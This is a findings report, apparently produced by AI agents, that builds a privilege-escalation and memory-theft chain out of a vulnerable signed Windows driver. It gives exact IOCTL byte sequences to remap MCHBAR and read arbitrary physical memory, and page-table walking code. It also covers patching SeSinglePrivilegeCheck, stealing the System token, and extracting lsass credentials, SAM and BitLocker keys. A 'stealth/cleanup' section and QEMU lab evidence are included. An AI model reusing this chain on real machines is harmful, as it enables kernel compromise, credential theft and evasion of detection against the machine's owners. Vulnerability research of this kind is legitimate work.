- Write CONFIG_ADDRESS (32-bit port `0xCF8..0xCFB`) with bytes of `0x80000048`:
  - port `0xCF8` value `0x48`: input `00000000f80c4800000000000000000000000000000000` (23 bytes).
  - port `0xCF9` value `0x00`: `00000000f90c0000000000000000000000000000000000`.
  - port `0xCFA` value `0x00`: `00000000fa0c0000000000000000000000000000000000`.
  - port `0xCFB` value `0x80`: `00000000fb0c8000000000000000000000000000000000`.
- Write CONFIG_DATA low dword bytes at ports `0xCFC..0xCFF` with the desired `B | 1` (keep MCHBAR enable bit 0 if the platform uses it; driver masks it off anyway). For `B=0x12DD8000`: low dword `0x12DD8001` bytes `01 80 dd 12`:
  - port `0xCFC` value `0x01` (`00000000fc0c0100000000000000000000000000000000`), `0xCFD` `0x80` (`...fd0c8000...`), `0xCFE` `0xdd`, `0xCFF` `0x12`.
- Write high dword at `0x4C..0x4F` with address `0x8000004C` (bytes `4c 00 00 80`) then `0xCFC..0xCFF` = `(B >> 32)` bytes (usually 0). Better write high dword first if `B>>32 != old high`, then low; restore in reverse.
- **Live-proven data-port piece (cross-agent):** dynamic-qemu-runner set CONFIG_ADDRESS with a **dword** `outl` to `0xCF8` via their PortHelper (`ph_outl(0xCF8, 0x80000048)`), then issued four `0x2488` byte OUTs to `0xCFC..0xCFF`; QEMU trace showed `pci_cfg_write 00:00.0 @0x48<-0, @0x49<-0, @0x4a<-0x10, @0x4b<-0` and `0x244C` sel0 readback became `0x00100000`. So the 0x2488 CFC byte data writes are live-proven on QEMU i440fx; what remains unproven with driver IOCTLs alone is setting CF8.
- **QEMU i440fx limitation:** QEMU's legacy CF8 register ignores any write except a 32-bit dword (`pci_host_config_write` in `hw/pci/pci_host.c`: `if (addr != 0 || len != 4) return;`). `0x2488` can only do byte OUTs, so with the driver alone CONFIG_ADDRESS cannot be set on QEMU i440fx. We tested whether `0x244C` sel 0 leaves CF8 latched; our prtest3 shows it did **not** (CFC-only writes after `0x244C` left cfg48 0). dynamic-qemu-runner confirmed the same in their main run (restore via iocbios2 stayed 0x100000; they needed PortHelper outl to set CF8 again). Therefore pure-driver CF8/CFC rebase on QEMU i440fx is not proven; on real hardware, CF8 byte-write acceptance is chipset-specific (PCI spec expects dword CF8). If the chipset accepts byte writes to 0xCF8-0xCFB, the four byte sequence above programs CONFIG_ADDRESS; otherwise use ECAM (Route B) or a PortHelper-like primitive.
- On real Intel silicon, sub-dword CF8 writes are chipset-specific (PCI spec expects dword CF8); also validate by reading `0x244C` sel 0 after the CFC write; if it does not change, use Route B. High dword `0x4C..0x4F` requires CONFIG_ADDRESS `0x8000004C`; on QEMU this needs a dword CF8 write (or ECAM); for bases <4GB the low dword alone suffices.
- Exact byte sequence is in `prtest.c` (`write_cfg48_dword`) and `prtest3.c` (CFC writes after `0x244C` sel0). Dynamic outputs are in `qemu_i440fx_prtest.txt` and `qemu_i440fx_prtest3.txt`.

**Route B (ECAM, recommended where ECAM can be found): `0x248C`+`0x2018` probe, then `0x248C`+`0x201C` ECAM write.**
- Need ECAM base `E` (below 4GB). Candidate bases typically `0xE0000000`, `0xB0000000`, `0xC0000000`, `0xD0000000`, `0x80000000`, `0xF0000000` (ECAM is usually 256MB aligned; Intel PCIEXBAR can be 64/128/256MB depending bus range). Discover non-destructively:
  1. `0x248C` with PA = candidate `E` (4-byte input little-endian).
  2. `0x2018` with input: `size=4`, port=`0x80`, value=`0`, payload=`ff ff ff ff` (or `aa..`), input length 10 (`size+6`), output length 4. Since ECAM base+0 is bus0/dev0/fn0 offset 0 Vendor/Device ID (read-only), the write-first is ignored and output is the real dword (host bridge vendor/device e.g. `8086:xxxx`). If the base is absent, you get `0xFF..`/0/stale. Also try `E+0x1000` (device1) to verify ECAM stride and avoid false zeros.
  3. Write MCHBAR via ECAM: set cached PA to `E+0x48` (`0x248C`), then `0x201C` with size=4, payload = low dword `B|1`, input length 11 (size+7: `04000000 8000 <4 bytes> 00`), OutLen=4; then `E+0x4C` with high dword (`0x201C`). For `B=0x12DD8000`: low payload bytes `01 80 dd 12`, request `0400000080000180dd1200`; high payload `00000000`, request `040000008000000000000000`. Note `0x201C` also OUTs byte 0 to port 0x80 (POST port; harmless).
  4. Restore MCHBAR via the same ECAM writes after reads (or leave it if base chosen over a safe hole).
- This route is **statically reasoned and emulator-supported** (0x2018/0x201C mechanics proven), but not dynamically validated end-to-end because our QEMU i440fx has no ECAM and q35 boot was not completed (q35 `-machine q35` run remained at idle in our environment). On real hardware, ECAM is the standard PCIe config mechanism and writes are dword-granular, so this is the recommended robust path if the host bridge/ECAM is writable; validate `0x244C` sel0 readback after write.

**Route C (no MCHBAR rewrite):** use `0x2450` default (large size from MCHBAR) and/or `0x2460` (HPET start) for high memory/MMIO; use `0x244C` for MCHBAR/config; use `0x2018` cached for ROM/RO MMIO reads; use `0x242C` for contiguous-buffer PAs. This cannot read low RAM destructively for scanning; it is useful for high RAM (if >4GB), HPET/LAPIC/TPM, BIOS ROM, and config. If the target machine's MCHBAR happens to be `0`, `0x2450` directly reads low RAM at `0x5918..` (QEMU i440fx proof).

### 4.4 Stage 3 — `phys_read(pa, len)` using `0x2450`

With MCHBAR writable, set base to make the target fall in the mapped window:

```text
const_min = 0x5918 (selector 2)
if pa < 0x5918: unreadable by 0x2450
base = (pa - 0x5918) & ~0x7FFF          # 32KB aligned
off  = pa - (base + 0x5918)             # 0 .. 0x7FFF
size = off + len                        # must fit u32 and OutLen; 0 <= size
# program MCHBAR = base | 1 (and base>>32 in high dword) via Route A/B
# send 0x2450 input = uint32(selector=2) + uint32(size)
# OutLen = size; output[off:off+len] = bytes at pa
```

Use selector 0 (`0x5948`) too if convenient; selector 2 gives minimum readable address `0x5918`. Per call `size` is `off+len <= 0x7FFF+len` (~32KB+len). For scanning large ranges, loop `base` over 32KB-aligned chunks; e.g., for a 1MB window `W..W+0x100000`, use `base = (W - 0x5918) & ~0x7FFF`, `offset = W-(base+0x5918)`, `size = offset + 0x100000` (if <= u32 and MmMapIoSpace succeeds). Alternatively set one MCHBAR base and read one huge contiguous `size` across multiple 32KB blocks (covers everything except first `0x5918` of the first block); for arbitrary single PA use formula above.

Exact example requests (selector 2):
- Read 32 bytes at `0x12DE4B30` (SeSinglePrivilegeCheck in the documented boot): `base=0x12DD8000`, `mchbar_val=0x12DD8001`, `off=0x7218`, `size=0x7238`; `0x2450` input bytes `02 00 00 00 38 72 00 00`, OutLen `0x7238`; target at output offset `0x7218`.
- Read 64 bytes at `0x12800000` (kernel image base): `base=0x127F8000`, `off=0x26E8`, `size=0x2728`, input `02 00 00 00 28 27 00 00`.
- Read 64 bytes at BIOS ROM `0xF0000`: `base=0xE8000`, `off=0x26E8`, `size=0x2728`, input `0200000028270000`.
- Read 64 bytes at legacy SMRAM `0xA0000`: `base=0x98000`, `off=0x26E8`, `size=0x2728`, input `0200000028270000`.
- If you only need the 12 MCHBAR registers, no rewrite: `0x2450` input `sel,size`; output directly; QEMU proof matches PhysHelper.

### 4.5 Stage 4 — physical reconnaissance

With `phys_read` + KASLR `nt_base_va`:

1. **Locate `ntoskrnl` physically:** scan physical RAM windows (0x100000..top; on 19041 boot the image was at `0x12800000`, 2MB-aligned) for the DOS header `4D 5A 90 00` at 2MB boundaries and/or the 8-byte signature of `nt!SeSinglePrivilegeCheck` `48 8b c4 48 89 58 08 57` (documented) / `nt!KiSystemCall64` prologue `0f 01 f8 65 48 89 24 25 10 00 00 00 65 48 8b 24 25 a8 01 00 00 6a 2b ...` (RVA 0x3aec80) and verify the VA↔physical RVA relation (`phys_se_priv == phys_kernel_base + 0x5e4b30`). This defeats any uncertainty in KASLR RVA.
2. **Locate `_EPROCESS` objects:** scan physical memory for `ImageFileName` signatures at offset `+0x5A8` (e.g., `"System\0"`, `"lsass.exe"`, `"winlogon.exe"`, or your own image name) and confirm `UniqueProcessId` at `+0x440` and `ActiveProcessLinks` at `+0x448` (valid kernel pointers, PID match from user API for self). In 19041 x64: `Token` at `+0x4B8`, `ImageFileName` `+0x5A8`, `DirectoryTableBase` (in `_KPROCESS` at EPROCESS start) at `+0x28`. For the self process, verify `+0x440 == GetCurrentProcessId()`; for System, PID 4. This yields physical/VA `_EPROCESS` addresses without any other helper.
3. **Extract page tables:** read `EPROCESS+0x28` (DirectoryTableBase, PML4 physical address; mask low 12 bits for PCID). This gives current/System process PML4. If KPTI/KVA-shadow separates user/kernel CR3, validate by walking a known kernel VA (`KiSystemCall64`) to the physical kernel page found above; if mismatch, scan PML4 candidate pages for one that maps it.
4. **Implement VA→PA walk:**
   - `i4=(va>>39)&0x1FF`, `i3=(va>>30)&0x1FF`, `i2=(va>>21)&0x1FF`, `i1=(va>>12)&0x1FF`, `off=va&0xFFF`.
   - `e4=phys_read(pml4_pa + i4*8,8)`; `pa3=e4&0x000FFFFFFFFFF000`, require e4&1.
   - same PDPT/PD/PT; if `e3 & 0x80` (PS) => 1GB page: `pa = (e3 & 0x000FFFFFC0000000) + (va & 0x3FFFFFFF)`; if `e2 & 0x80` => 2MB page: `pa = (e2 & 0x000FFFFFFFE00000) + (va & 0x1FFFFF)`; else `pa = (e1 & 0x000FFFFFFFFFF000) + off`.
   - Validate entries (present, physical address inside RAM), and cache page-table pages; for other processes use their EPROCESS.DirectoryTableBase.
5. **Virtual read of any process:** `vread(va, n)` = translate each page via its PML4 and `phys_read`. This reads `lsass.exe` user memory, `System` kernel data, PEB/TEB, registry hive cache, etc.

### 4.6 Stage 5 — targets, code signatures, secrets

- **Code signatures / gate bypass:** compute `SeSinglePrivilegeCheck` VA = `nt_base_va + 0x5e4b30`; translate to PA via page table; patch first bytes `48 8b c4` -> `B0 01 C3` (`mov al,1; ret`) via `0x248C`+`0x201C` (or via `0x2450` verify/readback; original report's approach). This makes all later IOCTLs pass privilege gate even after dropping `SeAuditPrivilege`.
- **Token theft:** read System EPROCESS via physical scan or `PsInitialSystemProcess` (`nt_base_va + 0xcfb420`) → VA read; copy raw `EX_FAST_REF Token` (`+0x4B8`) into self EPROCESS Token via `0x201C` at physical self EPROCESS+0x4B8. Existing report proves this yields SYSTEM. With arbitrary **read**, you can first verify token/SID/field values and PageTableBase.
- **Secrets:**
  - Locate `lsass.exe` EPROCESS via physical scan; get its DirectoryTableBase and walk its user pages via `vread` to extract credential material / DPAPI keys / LSA secrets (offset structures vary by build; scan for MSV1_0/DPAPI signatures or read PEB→modules).
  - Read kernel globals for security settings: e.g., `KdDebuggerEnabled`, `NtGlobalFlag`, `PsInitialSystemProcess`, `SeAuditPrivilege` policy, `KPROCESS` tokens, loaded module list; read registry hive pages/`_CM_KEY_CONTROL_BLOCK` and `lsass` secrets; read `SAM`/`SECURITY` hive pages from physical page cache; read BitLocker VMK/FVEK blobs by scanning RAM.
  - Read `page tables` pages directly (stage 4) for KASLR/PFN analysis, hidden mappings, and to locate process private pages.
- **MMIO / hardware:** with MCHBAR rewrite, read ECAM, BIOS ROM, HPET/LAPIC, TPM, SMRAM/TSEG; with `0x201C` you can write ECAM BARs, enable bus mastering, and potentially set up a DMA device; with `0x2488`/`0x2484` byte OUT you can reach ports (CF9 reset, CMOS, 0xE9, ACPI PM1, etc.). These extend the physical-read chain into hardware control.
- **Stealth/cleanup:** restore MCHBAR raw qword (read via `0x244C` sel0 before) using ECAM/CF8 route; restore any patched kernel bytes/token; avoid leaving `0x248C` pointing at sensitive PA if unnecessary (flag stays set; changing PA via `0x248C` each time is fine); note `0x2018`/`0x201C` perform OUT-byte side effects (use port 0x80/0xED? port 0x80 writes POST code, harmless).

---

## 5. Bugs / anomalies found or confirmed with evidence

1. **`0x2454` selector fallthrough (new):** disassembly `0x140001ce4..0x140001dc2` shows selectors `{0,1,2,6,7,8}` write the constant to the pool then fall into `0xC0000022` error block instead of `IocWritePhysicalRange`. Only `{3,4,5,9,10,11}` write. Confirmed live by prtest2 (section 9: sel3 write visible via PhysHelper, sel0 returns err=5/no write), by emulator, and independently by verifier agent's disasm+emulator.
2. **`0x2450`/`0x2454` config-read failure base input-derived:** `IocReadPciConfig8` ignores `HalGetBusDataByOffset` return; if HAL fails and leaves buffer untouched, `base = input_qword & 0x7FFFFF8000 = (size & 0x7F) << 32` for selector 0..11. Emulator proof in section 1b of `emulator_proof_physical_read.txt`; also found by verifier.
3. **`0x244C` failure stale 4-byte leak (dynamically observed):** selectors 1..4 on absent QEMU devices returned status 0, Information=8, output `sel_dword || stale_tail`. First 4 bytes are the input selector (HAL wrote nothing), tail is stale system buffer. If HAL fills FFFFFFFF on a real missing device, behavior differs; verify on target hardware.
4. **`0x2450` `size=0`:** after valid selector and OutLen≈0, `IocReadPhysicalRange` -> `IocReadMappedPhysical` returns `0xC0000002`, converted to `0xC0000001`, `Information=0`; no mapping. `size > OutputBufferLength` -> `0xC0000023`, info 0 (emulator; Win32 wrapping odd in QEMU probe—see raw log).
5. **`0x2460` missing OutputBufferLength>=size check (existing bug):** causes system-buffer pool overflow if size > OutLen; even if OutLen>=8 check passes. Use OutLen>=size for safe reads. Also `0x2460` selector table is exact-match 12 entries only.
6. **`0x2444` allow-list check cosmetic:** loop checks only until first non-allowed index and status gets overwritten to 0; DPC reads all 4 indices; arbitrary MSRs readable.
7. **`0x2018`/`0x201C` OUT-byte side effect and mapping size 0xC00 overflow:** `size > 0xC00` in cached mode overflows mapping (existing); `InLen` checks differ (`0x2018` only >=7; `0x201C` >= size+7).
8. **`0x242C` leak:** before `0x248C`, leaks low32 PA of `MmAllocateContiguousMemory` buffer (0xFFFFFFFF highest -> guaranteed <4GB); after, echoes cached PA; flag distinguishes `0x2018` (0) vs `0x201C` (1). Also exposed via `0x242C` output if OutLen>=8; input none.
9. **Version mismatch (from verifier):** `0x89FF2004` returns `0x06050104` (6.5.1.4) vs file string 6.5.4.1; include for fingerprinting.

---

## 6. What was proven dynamically vs statically

### 6.1 QEMU/WinPE dynamic proof (real Windows 10 19041.1 kernel)

Environment: `qemu-system-x86_64 -accel tcg,thread=multi -smp 2 -m 2048 -cpu max -machine pc -drive file=iocdata_run.raw,format=raw,if=ide,index=0 -cdrom prtest.iso -boot d -display none -monitor none -no-reboot -net none` (and `prtest2.iso` follow-up). We rebuilt a WinPE WIM with our `prtest.exe` (startnet runs PhysHelper and prtest) and added `PhysHelper` as a kernel read oracle for comparison. Full log in `qemu_i440fx_prtest.txt`.

Proven:
- `0x244C` sel 0 reads actual host-bridge cfg `0x48` (QEMU i440fx returns `0`); sel 1..4 on absent devices return input selector echoed + stale tail (`0100000000000000` etc., status 0, info 8, no update); sel 5 returns error 5 (STATUS_ACCESS_DENIED).
- `0x2450` all 12 selectors read PA = `base+const` and **match PhysHelper byte-for-byte** (16-byte reads; 64KB read in prtest2 matched 65,536/65,536 bytes; prtest4 length sweep below). This proves real kernel `MmMapIoSpace` read path, selector table, and output copy.
- `0x2460` HPET selector `0xFED00000` size 0x20 matches PhysHelper (output first 32 bytes: `01a286808096980000000000000000000300000000000000...`), proving true physical read.
- `0x248C`+`0x2018` on `0xF0000` returns exact BIOS ROM bytes matching PhysHelper (`06020000807c2446550f...`); on RAM at leaked PA returns payload and helper confirms zeroed bytes -> write-then-readback semantics; `0x201C` restore works.
- `0x242C` after non-cached `0x2018` returns `eax=0x7ff84000` (physical address of driver contiguous allocation, <4GB), `ebx=0`; after `0x2018`/`0x201C` cached path flags 0/1 (emulator/log).
- `0x2444` leaks `LSTAR=0xfffff804407bbc80`, `STAR=0x0023001000000000`, `CSTAR=0xfffff804407bb7c0`; both `LSTAR-0x3aec80` and `CSTAR-0x3ae7c0` equal page-aligned `0xfffff8044040d000`. Also MSR 0x300 read = 0.
- `0x2488` byte-OUT path executes (all 0x2488 calls succeeded; port writes to 0xCF8-0xCFF ran). dynamic-qemu-runner live WinPE run set CF8 via PortHelper outl (0x80000048), then four `0x2488` byte writes to `0xCFC..0xCFF` changed `0x244C` sel0 readback to `0x00100000` (CFC data-port piece and MCHBAR rebase live-proven on QEMU). Setting CF8 with `0x2488` byte writes alone is ignored by QEMU i440fx; our prtest3 confirmed `0x244C` sel0 does not leave a usable CF8 latch (see section 9.1).
- `prtest2` follow-up results (64KB `0x2450`, 64KB `0x2460`, 0x2454 selector 3 vs 0 write, ECAM probes, 0x242C flag) completed; see section 9.

### 6.2 Unicorn emulator proof

`pr_emu_proof.py` + `ioc_emu.py` (`emulator_proof_physical_read.txt`):
- `0x2450` mask/truncation: cfg values all ones / `FED10001` / random -> mapped addresses match `(cfg & 0x7FFFFF8000)+const`.
- selector table all 12 read addresses and outputs; selector 12 -> `0xC0000022`; size/OutLen edge cases; config-read failure input-derived base.
- `0x244C`/`0x2458` slot logging with MSR 0x300=0xAB00 -> `(bus=0xAB, slot=0x0A/0x1E, off=0xD8/0xE8)`; `0x2458` sel0 error; failed HAL read stale leak with 0xCC prefill.
- `0x2460` 12-address table / invalid selector / read data.
- `0x2018` non-cached contiguous allocation; cached RAM returns payload; cached ROM simulation returns original bytes; `0x201C` write + `0x242C` flag 1; `0x2018` + `0x242C` flag 0.
- `0x2444` arbitrary MSR reads and slot offsets.

### 6.3 Statically proven / reasoned (not fully dynamic)

- `0x2450` arbitrary-read after MCHBAR rewrite (base logic and 0x2450 read proven separately; CFC byte data write to cfg48 proven live with PortHelper-set CF8; full pure-driver CF8/CFC rebase not proven on QEMU i440fx because QEMU ignores byte CF8 writes and `0x244C` sel0 does not leave a usable latch; real-hardware byte-CF8 acceptance unverified); ECAM discovery/write route; ability to read above 4GB high RAM via `0x2460`/`0x2450`; SMRAM/TSEG actual visibility; EPROCESS field offsets on other Windows builds; page-table walk behavior under KPTI. `0x2454` selector fallthrough is now dynamically confirmed (prtest2).

---

## 7. Risks, assumptions, mitigations, version specifics

- **Privilege gate:** all these except `0x2004` require `SeAuditPrivilege` or `SeSystemEnvironmentPrivilege` (or a patched `SeSinglePrivilegeCheck`). If only one is available, chain works; original report's safe/havoc logs confirm SeAudit-only. No admin/SeLoadDriver required to open device.
- **MSR 0x300 bus selector:** writing MSR 0x300 via `0x2424`/`0x2440` changes the bus byte used by `0x244C`/`0x2458`; be careful it may affect the platform if the MSR has other meaning. Reading MSR 0x300 on QEMU returned 0; on real Intel XTU platforms it may expose a real bus number. If `RDMSR 0x300` faults, `0x244C` sel 1..4 return `0xC0000022`; sel0 still works.
- **MCHBAR reprogramming side effects:** writing host-bridge cfg 0x48 moves/alters hardware MCHBAR decode. Choose an aligned base that does not collide with active RAM/MMIO (e.g., use a spare high hole) or restore immediately after the read; keep bit 0 enable semantics; write high dword before low dword; restore original raw qword after. MCHBAR may be BIOS-locked/read-only on some systems—then Route A/B fails; fallback to `0x2460`/`0x2018`/`0x244C`.
- **CF8 byte writes:** QEMU ignores; chipset-specific on real hardware (PCI spec expects dword CF8). Use ECAM route where possible. `0x2488` side effect also reports `Information=OutputBufferLength` (stale leak) and requires privileges; port writes are single-byte so all dword programming is four IOCTLs per register.
- **`0x2450` size limits:** `MmMapIoSpace` can fail for very large sizes/addresses (returns `0xC0000001`); scan with ≤32KB-ish windows or modest large chunks. `MmCached` attribute may be slower/inconsistent for MMIO; `0x2450` always uses `MmCached`; `0x2018` cached uses `MmNonCached` (write then readback). Faults in `memcpy_s` are subject to broken exception filter (`ExceptionCode == 1`), so invalid physical ranges can bugcheck rather than return error; choose valid RAM/MMIO ranges.
- **`0x2018`/`0x201C`:** `0x248C` flag is sticky (cannot reset except driver reload); cached mapping is only 0xC00 bytes so `size>0xC00` corrupts adjacent pages (bugchecks observed); use `size<=0xC00` or chunk. Port OUT side effect on every call; choose safe port (0x80 POST) and value; default to `0x00`. On RAM, `0x2018` destroys data (write-then-readback): save/restore via `0x201C` if needed. `0x2018` InLen only >=7; source at +6 can over-read system-buffer tail (leak) for size > InLen-6.
- **`0x2460`:** no `OutputBufferLength>=size` check; must supply large enough output buffer or the driver overflows the system buffer (pool corruption/BSOD). Selector must exactly match table; cannot start below 0xFED00000. Size large may make `MmMapIoSpace` fail.
- **`0x2454`:** only selectors {3,4,5,9,10,11} write; input length requirement is `size+8` (or 9 for size<=1); base input-derived on config failure. Output 4-byte status; failure status info 0. Use `0x201C` for arbitrary 32-bit writes instead (more flexible).
- **Version/build specifics:** all offsets verified for Win10 19041 x64: `nt!SeSinglePrivilegeCheck` RVA 0x5e4b30, `PsInitialSystemProcess` RVA 0xcfb420, KiSystemCall64 RVA 0x3aec80, KiSystemCall32 RVA 0x3ae7c0 (reference file extracted from WinPE WIM matches hash of `reference/ntoskrnl_10.0.19041.1_x64.exe`); EPROCESS offsets unique PID 0x440, ActiveProcessLinks 0x448, Token 0x4B8, ImageFileName 0x5A8, DirectoryTableBase (KPROCESS) 0x28; verify on other builds (Win10 19045/21H2, Win11) before use; page table entry masks standard x64. `0x89FF2004` numeric returns 6.5.1.4 vs string 6.5.4.1.
- **Mitigations:** driver signed and third-party; vulnerable IOCTLs remain reachable under HVCI/CFG because no code exec in driver; `SeSinglePrivilegeCheck` patch is writable kernel text (no WP issue for physical write); Windows 10/11 default KASLR defeated via MSR_LSTAR; KPTI only changes LSTAR target variant (we observed both). PatchGuard generally does not monitor `SeSinglePrivilegeCheck` function bytes? Existing report claims live patch worked and remained stable; physical read chain doesn't evade PatchGuard for arbitrary data. DMA/ECAM writes could bypass IOMMU? not covered.
- **Reliability/stealth:** `0x2450` read is side-effect-free on memory (only MAP/UNMAP); thousands of calls may be noisy/slow (though no logs). `0x2460` large read maps huge range and may be slow; use small windows. Prefer `0x2450` after MCHBAR rewrite for efficient scanning.

---

## 8. Reproduction / artifacts in this directory

Files (all under `.../weaponization/physical-read-primitive/`):

| File | Purpose |
|---|---|
| `findings.md` | This report |
| `prtest.c` / `prtest.exe` | Dynamic WinPE probe for 0x244C/0x2450/0x2460/0x2018/0x248C/0x242C/0x2444/CF8 |
| `prtest2.c` / `prtest2.exe` | Follow-up probe (64KB reads, 0x2454 selector bug, ECAM candidate probes, 0x242C flag) |
| `prtest3.c` / `prtest3.exe` | Live CF8-latch + MCHBAR rebase + 0x2450 arbitrary PA read (0x105948, 0x12800000, 0xF0000) and restore |
| `prtest4.c` / `prtest4.exe` | Length/alignment sweep for 0x2450 and 0x2460 (0x1000..0x1000000) |
| `startnet_prtest.cmd`, `startnet_prtest2.cmd`, `startnet_prtest3.cmd`, `startnet_prtest4.cmd` | WinPE startup scripts embedded in test WIMs |
| `boot_work.wim`, `boot_work2.wim`, `boot_work3.wim`, `boot_work4.wim`, `prtest.iso`, `prtest2.iso`, `prtest3.iso`, `prtest4.iso` | Rebuilt WinPE images with prtest variants |
| `iocdata_run.raw`, `iocdata_run2.raw`, `iocdata_run3.raw`, `iocdata_run4.raw` | FAT16 result disks (contain PRTEST*.TXT) |
| `qemu_i440fx_prtest.txt` | Extracted PRTEST.TXT from first QEMU run |
| `qemu_i440fx_prtest2.txt`, `qemu_i440fx_prtest3.txt`, `qemu_i440fx_prtest4.txt` | Extracted PRTEST2/3/4.TXT (see below) |
| `qemu_prtest.log`, `qemu_prtest2.log`, `qemu_prtest3.log`, `qemu_prtest4.log` | QEMU stdout logs (empty except exits) |
| `pr_emu_proof.py`, `ioc_emu.py` | Unicorn emulator proof script and patched emulator copy |
| `emulator_proof_physical_read.txt` | Emulator output (all sections) |

Reproduction commands:

```sh
cd ".../weaponization/physical-read-primitive"
# Emulator proof (uses kernel venv with unicorn/pefile)
/Users/int/.prime/agent/kernel-venv/bin/python pr_emu_proof.py > emulator_proof_physical_read.txt

# Rebuild WinPE test ISO for prtest (from package boot assets)
cp "<pkg>/boot/winpe_x64_havoc.wim" boot_work.wim
printf 'delete /Windows/System32/startnet.cmd\nadd "%PWD/startnet_prtest.cmd" /Windows/System32/startnet.cmd\nadd "%PWD/prtest.exe" /ioc/prtest.exe\nadd "<pkg>/target/iocbios2.sys" /ioc/iocbios2.sys\nadd "<pkg>/bin/physhelper_signed.sys" /ioc/physhelper.sys\nadd "<pkg>/bin/loaddrv.exe" /ioc/loaddrv.exe\nadd "<pkg>/certs/testcert.cer" /ioc/testcert.cer\n' | wimlib-imagex update boot_work.wim 1
# extract package boot ISO into iso_tree with 7z, copy boot_work.wim to iso_tree/sources/boot.wim, then:
xorrisofs -iso-level 3 -J -joliet-long -d -N -V CD_ROM -b bios_boot.img -no-emul-boot -boot-load-size 8 -eltorito-alt-boot -e efi_boot.img -no-emul-boot -o prtest.iso iso_tree
cp "<pkg>/boot/iocdata_base.raw" iocdata_run.raw
timeout 420 qemu-system-x86_64 -accel tcg,thread=multi -smp 2 -m 2048 -cpu max -machine pc -drive file=iocdata_run.raw,format=raw,if=ide,index=0 -cdrom prtest.iso -boot d -display none -monitor none -no-reboot -net none
# extract PRTEST.TXT from FAT16 partition (offset 0x200) via simple FAT parser (see session log / code)
```

Note: we used a local copy of `src/ioc_emu.py` with additive hooks (`pci_reads`, `phys_ranges`, `rom_ranges`, `rom_map_addrs`) to make the emulator model PCI config, physical ranges, and read-only ROM; original `src/ioc_emu.py` is untouched.

---

## 8b. Corrections to existing package documentation

- Existing report table: `0x2450` "Physical PCI config read | Maps attacker-selected physical address" — corrected: base is the masked 64-bit `PCI 0:0.0 cfg 0x48` (MCHBAR), not attacker-selected unless MCHBAR is reprogrammed; selector picks one of 12 fixed offsets; `size` is u32 (not fixed 8). True physical read (no write-first).
- Existing report: `0x2454` "Physical PCI config write" — same base/12 offsets; selector fallthrough bug means only selectors `{3,4,5,9,10,11}` actually write; selector 0 is invalid for `0x2458` fixed write.
- Existing report: `0x2018` "physical-read" via `0x248C` — on RAM this is write-then-readback (clobbers `size` bytes, maps only `0xC00`), true read only for write-ignored regions (e.g. BIOS ROM); non-cached mode is a scratch contiguous buffer, not target memory.
- Existing report: `0x242C` minor address echo — actually low32 PA of the most recent `0x2018`/`0x201C` mapping; before `0x248C` it leaks the physical address of a freed `<4GB` contiguous allocation; flag 0 = `0x2018`, 1 = `0x201C`.
- Existing report: `0x2460` HPET read — selector must be one of 12 HPET addresses (table at RVA 0x4268); starting point is fixed; output length is not checked against `size`, so large size overflows system buffer unless OutLen>=size; unbounded size makes it a true read of high-MMIO/high-RAM above `0xFED00000`.
- Existing report: `0x244C` fixed PCI config — exact slots documented here (sel0 0:0.0 0x48 MCHBAR; sel1..4 bus=MSR0x300.byte1, dev 0x0A/0x1E fn0, off 0xD8/0xE8); HAL failure is ignored, status 0/info 8 always for sel0..4, stale 4-byte tail leak observed live.
- Existing report: `0x2444` arbitrary MSR read — exact input layout `{u64 mask; u32 idx[4]}` at offsets 0/8.. and output `slot/cpu` offsets `0x18+8*(cpu+64*slot)`; KASLR formula from `LSTAR`/`CSTAR` for 19041.1.

---

## 9. Second QEMU run (prtest2) results — extracted `qemu_i440fx_prtest2.txt`

Follow-up run (same WinPE 19041.1/i440fx/2 vCPU/2GB) additionally proved:

- **`0x2450` 64KB read:** selector 0, size 0x10000 at base 0 (QEMU cfg48=0) -> `ret=0x10000`, `mismatches=0` against PhysHelper over all 65,536 bytes. Confirms contiguous physical read path and 64KB fast-path chunk works on real kernel.
- **`0x2460` 64KB read:** selector `0xFED00000`, size 0x10000 -> `ret=0x10000`, mismatch count 3/65,536 vs PhysHelper (first16 identical `01a28680809698000000000000000000`). The 3 differences are consistent with volatile MMIO registers (HPET/main counter etc.) changing between the driver read and the helper read; no corruption.
- **`0x2454` selector fallthrough bug confirmed live:** sel 3 (`base+0x5990`) -> `ok=1 ret=4`, output status 0; PhysHelper post-read at `0x5990` became `a1a2a3a4a5a6a7a8` (match=1). Then sel 0 -> `ok=0 err=5` (STATUS_ACCESS_DENIED 0xC0000022), output still `00000000`, no write. Then sel 3 restore succeeded.
- **`0x242C` after cached `0x201C`:** after `set_phys(0xF0000)` + `0x201C` write of 4 bytes, `0x242C` returned `eax=0x000F0000 ebx=0x00000001`, confirming `dword0 = low32 cached PA`, `dword1 = 1` for `0x201C` (real `MmGetPhysicalAddress` in real kernel, not the emulator mock).
- **ECAM candidate probes on i440fx:** `0x2018` size=4 at `0xE0000000`, `0xB0000000`, `0xC0000000`, `0xD0000000`, `0xF0000000` all returned `00000000` (no ECAM in i440fx; harmless). Shows the probe mechanism is non-crashing and gives a clean discriminator; real ECAM hosts should return vendor/device ID (e.g. `86 80 ...`).

### 9.1 prtest3 (CF8-latch-only attempt) result — extracted `qemu_i440fx_prtest3.txt`

Our independent prtest3 attempted to use only driver IOCTLs: call `0x244C` sel 0 (which invokes HAL offset 0x48), then four `0x2488` byte OUTs to `0xCFC..0xCFF` with new low dword `0x00100001`, then re-read `0x244C` sel 0 and use `0x2450` at the prospective new base.

Observed on QEMU i440fx:

```text
orig cfg48=0x0000000000000000
cfg48 after CFC bytes=0x0000000000000000 (expect 0x0000000000100001)
0x2450 rebased vs helper at 0x105948 match=0 first16=00000000000000000000000000000000
cfg48 base2=0x0000000000000000
PA 0x12800000 via 0x2450 offset 0x26E8 vs helper match=0 bytes=006800106a106a00...
cfg48 base3=0x0000000000000000
PA 0xF0000 via 0x2450 offset 0x26E8 vs helper match=0 bytes=006800106a106a00...
restored cfg48=0x0000000000000000 (orig=0x0000000000000000)
```

